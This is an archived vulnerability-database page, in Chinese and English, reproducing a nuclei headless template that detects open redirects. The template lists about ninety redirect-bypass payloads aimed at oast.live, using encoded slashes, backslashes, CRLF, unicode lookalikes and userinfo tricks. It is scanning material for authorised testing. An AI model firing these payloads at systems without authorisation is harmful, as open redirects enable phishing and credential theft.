---
title: 'headless-open-redirect: Open Redirect - Detect'
cve: ''
severity: 中危
type: ''
vendor: ''
product: headless
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/headless/headless-open-redirect.yaml
biupoc_url: https://poc.biu.life/ti/Ydbx-tJpKu1M9yVmXpTPOzEcrfftcZBdTuDrHDql6ABuLZqe7IQ1whm8FYS9ALdlPex6riTvQ-RBpzoCwyg
references:
- https://github.com/projectdiscovery/nuclei-templates/issues/11885
- https://github.com/projectdiscovery/nuclei-templates/issues/7916
- https://github.com/projectdiscovery/nuclei-templates/issues/3726
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/headless/headless-open-redirect.yaml
- https://github.com/random-robbie/open-redirect
- https://github.com/projectdiscovery/nuclei-templates
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.1.7
---

# headless-open-redirect: Open Redirect - Detect

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Ydbx-tJpKu1M9yVmXpTPOzEcrfftcZBdTuDrHDql6ABuLZqe7IQ1whm8FYS9ALdlPex6riTvQ-RBpzoCwyg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：headless
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

An open redirect was detected. An attacker can redirect a user to a malicious site and possibly obtain sensitive information, modify data, and/or execute unauthorized operations.

## PoC

```yaml
id: headless-open-redirect

info:
  name: Open Redirect - Detect
  author: theamanrawat
  severity: medium
  description: |
    An open redirect was detected. An attacker can redirect a user to a malicious site and possibly obtain sensitive information, modify data, and/or execute unauthorized operations.
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 6.1
    cwe-id: CWE-601
  tags: redirect,generic,headless,vuln

headless:
  - steps:
      - args:
          url: '{{BaseURL}}/{{redirect}}'
        action: navigate

      - action: waitload
    payloads:
      redirect:
        - '%09/oast.live/'
        - '%5C%5Coast.live/%252e%252e%252f'
        - '%5Coast.live'
        - '%5coast.live/%2f%2e%2e'
        - '%5c{{RootURL}}oast.live/%2f%2e%2e'
        - '../oast.live'
        - '.oast.live'
        - '/%5coast.live'
        - '////\;@oast.live'
        - '////oast.live'
        - '///oast.live'
        - '///oast.live/%2f%2e%2e'
        - '///oast.live@//'
        - '///{{RootURL}}oast.live/%2f%2e%2e'
        - '//;@oast.live'
        - '//\/oast.live/'
        - '//\@oast.live'
        - '//\oast.live'
        - '//\toast.live/'
        - '//oast.live/%2F..'
        - '//oast.live//'
        - '//%69%6e%74%65%72%61%63%74%2e%73%68'
        - '//oast.live@//'
        - '//oast.live\toast.live/'
        - '//https://oast.live@//'
        - '/<>//oast.live'
        - '/\/\/oast.live/'
        - '/\/oast.live'
        - '/\oast.live'
        - '/oast.live'
        - '/oast.live/%2F..'
        - '/oast.live/'
        - '/oast.live/..;/css'
        - '/https:oast.live'
        - '/{{RootURL}}oast.live/'
        - '/〱oast.live'
        - '/〵oast.live'
        - '/ゝoast.live'
        - '/ーoast.live'
        - '/ｰoast.live'
        - '<>//oast.live'
        - '@oast.live'
        - '@https://oast.live'
        - '\/\/oast.live/'
        - 'oast%E3%80%82live'
        - 'oast.live'
        - 'oast.live/'
        - 'oast.live//'
        - 'oast.live;@'
        - 'https%3a%2f%2foast.live%2f'
        - 'https:%0a%0doast.live'
        - 'https://%0a%0doast.live'
        - 'https://%09/oast.live'
        - 'https://%2f%2f.oast.live/'
        - 'https://%3F.oast.live/'
        - 'https://%5c%5c.oast.live/'
        - 'https://%5coast.live@'
        - 'https://%23.oast.live/'
        - 'https://.oast.live'
        - 'https://////oast.live'
        - 'https:///oast.live'
        - 'https:///oast.live/%2e%2e'
        - 'https:///oast.live/%2f%2e%2e'
        - 'https:///oast.live@oast.live/%2e%2e'
        - 'https:///oast.live@oast.live/%2f%2e%2e'
        - 'https://:80#@oast.live/'
        - 'https://:80?@oast.live/'
        - 'https://:@\@oast.live'
        - 'https://:@oast.live\@oast.live'
        - 'https://;@oast.live'
        - 'https://\toast.live/'
        - 'https://oast.live/oast.live'
        - 'https://oast.live/https://oast.live/'
        - 'https://www.\.oast.live'
        - 'https:/\/\oast.live'
        - 'https:/\oast.live'
        - 'https:/oast.live'
        - 'https:oast.live'
        - '{{RootURL}}oast.live'
        - '〱oast.live'
        - '〵oast.live'
        - 'ゝoast.live'
        - 'ーoast.live'
        - 'ｰoast.live'
        - 'redirect/oast.live'
        - 'cgi-bin/redirect.cgi?oast.live'
        - 'out?oast.live'
        - 'login?to=http://oast.live'
        - '#/oast.live'
        - '%0a/oast.live/'
        - '%0d/oast.live/'
        - '%00/oast.live/'
    stop-at-first-match: true
    matchers:
      - type: word
        part: body
        words:
          - "Interactsh Server"
# digest: 4b0a00483046022100d2e126bcc335cc4484d188087554401ae93f26604f0787ab2ba6caed11d6f020022100b730ba1719137c020037f0f0d8cb086199eda7388cad010c245dd4392ce60694:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_headless-open-redirect-open-redirect-detect.yaml`](../../pocs/2025/2025_headless-open-redirect-open-redirect-detect.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/headless/headless-open-redirect.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/11885
- https://github.com/projectdiscovery/nuclei-templates/issues/7916
- https://github.com/projectdiscovery/nuclei-templates/issues/3726
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/headless/headless-open-redirect.yaml
- https://github.com/random-robbie/open-redirect
- https://github.com/projectdiscovery/nuclei-templates
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.1.7
